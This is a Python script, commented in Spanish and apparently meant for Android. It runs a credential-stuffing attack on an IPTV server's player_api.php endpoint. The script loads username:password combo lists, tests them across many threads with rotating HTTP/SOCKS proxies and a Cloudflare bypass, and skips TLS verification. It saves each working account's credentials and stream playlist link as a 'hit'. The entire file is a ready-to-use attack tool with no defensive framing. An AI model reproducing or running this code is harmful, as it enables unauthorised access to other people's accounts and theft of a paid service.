# -*- coding: utf-8 -*-
import socket
import urllib3
import os
import sys
import time
import datetime
import random
import re
import threading
import pathlib
import requests
import logging
from requests.packages.urllib3.exceptions import InsecureRequestWarning

# Deshabilitar warnings
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
logging.captureWarnings(True)

# Configuración global
socket.setdefaulttimeout(120)
HOST = "dalive.site:8080"          # Único servidor objetivo
PORTAL = HOST
USER_AGENT = "Mozilla/5.0 (Linux; Android 9; ANE-LX3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.91 Mobile Safari/537.36"
HEADERS = {
    'content-type': 'application/json; charset=UTF-8',
    'User-Agent': USER_AGENT,
    'Host': PORTAL,
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'gzip'
}

# Directorios necesarios
for d in ['/sdcard/combom3u', '/sdcard/Hits/AK-47', '/sdcard/Proxies', '/sdcard/sound']:
    if not os.path.exists(d):
        os.makedirs(d)

# Variables globales para proxies (cargados una sola vez)
proxy_list = []
proxy_type = ""
Pro = 'n'

# Solicitudes con CFScrape si es posible
try:
    import cfscrape
    sess = requests.Session()
    ses = cfscrape.create_scraper(sess=sess)
except:
    ses = requests.Session()
ses.timeout = 8  # timeout más agresivo para acelerar

# Variables globales
hit_count = 0
hora_inicio = time.time()
current_time = time.strftime("%Y-%m-%d -- %H:%M:%S", time.localtime())
hora_ini = time.strftime("%H:%M:%S", time.localtime())

def clear():
    os.system('clear')

def slow_print(text, delay=0.02):
    for ch in text:
        sys.stdout.write(ch)
        sys.stdout.flush()
        time.sleep(delay)

# Banner simple
def show_banner():
    clear()
    print("""
    ====================================
       SCANNER ZONA-TV-LITE  - RUAH DE CHILE
       SOLO PARA GUAPOS Y SEXYS
    ====================================
    """)

def yaz(hits_text):
    """Guardar hits en archivo (sin emojis)"""
    filename = f"/sdcard/Hits/{PORTAL.replace(':', '_').replace('/', '')}_RUAH.txt"
    with open(filename, 'a+', encoding='utf-8') as f:
        f.write(hits_text + '\n')

def onay(veri, user, pas):
    """Procesar un hit y mostrar/guardar en el formato requerido"""
    global hit_count
    try:
        status = veri.split('status":')[1].split(',')[0].replace('"', '')
        if status != 'Active':
            return

        # Extraer datos del JSON
        realm = veri.split('url":')[1].split(',')[0].replace('"', '')
        port = veri.split('port":')[1].split(',')[0].replace('"', '')
        user_api = veri.split('username":')[1].split(',')[0].replace('"', '')
        pass_api = veri.split('password":')[1].split(',')[0].replace('"', '')
        exp_date = veri.split('exp_date":')[1].split(',')[0].replace('"', '')
        if exp_date == "null":
            exp_date = "Unlimited"
        else:
            exp_date = datetime.datetime.fromtimestamp(int(exp_date)).strftime('%Y-%m-%d')
        active_cons = veri.split('active_cons":')[1].split(',')[0].replace('"', '')
        max_cons = veri.split('max_connections":')[1].split(',')[0].replace('"', '')

        m3u_link = f"http://{realm}/get.php?username={user_api}&password={pass_api}&type=m3u_plus"

        # Formato exacto pedido
        output = f"""
===      RUAH DE CHILE  ===
   SCANNER ZONA-TV-LITE
SOLO PARA GUAPOS Y SEXYS 
Host: http://{PORTAL}
R-User: {user_api}
U-Pass: {pass_api}
A-Scan_date: {current_time}
H-Exp_date: {exp_date}
Status: {status}
Max_cons: {active_cons}/{max_cons}
List m3u: {m3u_link}
APP: A DESCARGAR DE LA PLAY STORE
https://play.google.com/store/apps/details?id=com.zonalite.app
"""
        print(output)
        yaz(output)
        hit_count += 1

        # Reproducir sonido si existe (opcional, sin errores)
        try:
            import androidhelper as sl4a
            ad = sl4a.Android()
            sound_path = "/sdcard/project/moneda.mp3"
            if os.path.exists(sound_path):
                ad.mediaPlay(sound_path)
        except:
            pass
    except Exception as e:
        pass

def get_random_proxy():
    """Devuelve un diccionario de proxy aleatorio según el tipo global"""
    global proxy_list, proxy_type
    if not proxy_list:
        return None
    proxy = random.choice(proxy_list)
    pt = proxy_type.lower()
    if pt == 'h':
        return {'http': proxy, 'https': proxy}
    elif pt == '4':
        return {'https': 'socks4://' + proxy}
    elif pt == '5':
        return {'https': 'socks5://' + proxy}
    return {'https': proxy}

def check_combo(user, pas, bot_id, current_line, total_lines, proxy_used):
    """Verifica una combinación user:pass"""
    global hit_count, Pro, proxy_type
    link = f"http://{PORTAL}/player_api.php?username={user}&password={pas}"
    veri = ""
    for _ in range(2):  # solo 2 reintentos para acelerar
        try:
            if Pro == 'y':
                proxy_dict = get_random_proxy()
                if proxy_dict:
                    resp = ses.get(link, headers=HEADERS, verify=False, proxies=proxy_dict, timeout=8)
                else:
                    resp = ses.get(link, headers=HEADERS, verify=False, timeout=8)
            else:
                resp = ses.get(link, headers=HEADERS, verify=False, timeout=8)
            veri = resp.text
            break
        except:
            time.sleep(0.5)
    if 'username' in veri:
        onay(veri, user, pas)

def worker(start, step, bot_id):
    """Función genérica para los hilos"""
    global totLen, uz, hit_count, current_time
    for idx in range(start, len(totLen), step):
        line = totLen[idx].strip()
        if not line or ':' not in line:
            continue
        try:
            user, pas = line.split(':', 1)
            user = user.strip()
            pas = pas.strip().replace('\n', '')
        except:
            continue
        oran = round((idx / uz) * 100, 2)
        # Mostrar estado en vivo (formato simple sin emojis)
        status_line = f"""
[+] Time: {current_time}
[+] Server: {PORTAL}
[+] User: {user}
[+] Pass: {pas}
[+] Hits: {hit_count}
[+] % : {oran}
[+] Bot: {bot_id}
[+] Total: {idx} de {uz}
"""
        sys.stdout.write("\033c")  # clear screen
        show_banner()
        print(status_line)
        check_combo(user, pas, bot_id, idx, uz, "Con proxy" if Pro == 'y' else "Sin proxy")

# ------------------ INICIO PROGRAMA ------------------
show_banner()

# Selección de combo
combo_dir = '/sdcard/combo/'
combos = [f for f in os.listdir(combo_dir) if f.endswith('.txt')]
if not combos:
    print("No se encontraron archivos .txt en /sdcard/combo/")
    sys.exit(1)

print("Combos disponibles:")
for i, f in enumerate(combos, 1):
    print(f"  {i}) {f}")
choice = input("Numero a escoger: ")
try:
    selected = combos[int(choice)-1]
    combo_path = os.path.join(combo_dir, selected)
except:
    print("Selección inválida")
    sys.exit(1)

with open(combo_path, 'r', errors='ignore') as f:
    totLen = f.read().splitlines()
uz = len(totLen)
print(f"Combo cargado: {selected} - {uz} lineas")

# Número de bots (hilos)
botsay = int(input("Numero de bots (1-30): "))
if botsay < 1:
    botsay = 1
if botsay > 30:
    botsay = 30

# Proxies?
Pro = input("Usar proxies? (Y/N): ").lower()
if Pro == 'y':
    proxy_file = input("Nombre del archivo de proxies (en /sdcard/combohits1/): ")
    if not proxy_file.endswith('.txt'):
        proxy_file += '.txt'
    proxy_path = f'/sdcard/combohits1/{proxy_file}'
    if not os.path.exists(proxy_path):
        print("Archivo de proxies no encontrado")
        sys.exit(1)
    proxy_type = input("Tipo de proxy (H)TTP/SOCKS(4)/SOCKS(5): ").lower()
    # Cargar proxies una sola vez
    with open(proxy_path, 'r', errors='ignore') as pf:
        proxy_list = [line.strip() for line in pf if line.strip()]
    print(f"Proxies cargados: {len(proxy_list)}")
else:
    proxy_list = []

# Crear y lanzar hilos
threads = []
for i in range(botsay):
    start = i + 1
    t = threading.Thread(target=worker, args=(start, botsay, f"Bot_{i+1:02d}"))
    threads.append(t)
    t.start()

# Esperar a que terminen
for t in threads:
    t.join()

print(f"\nEscaneo terminado. Total hits: {hit_count}")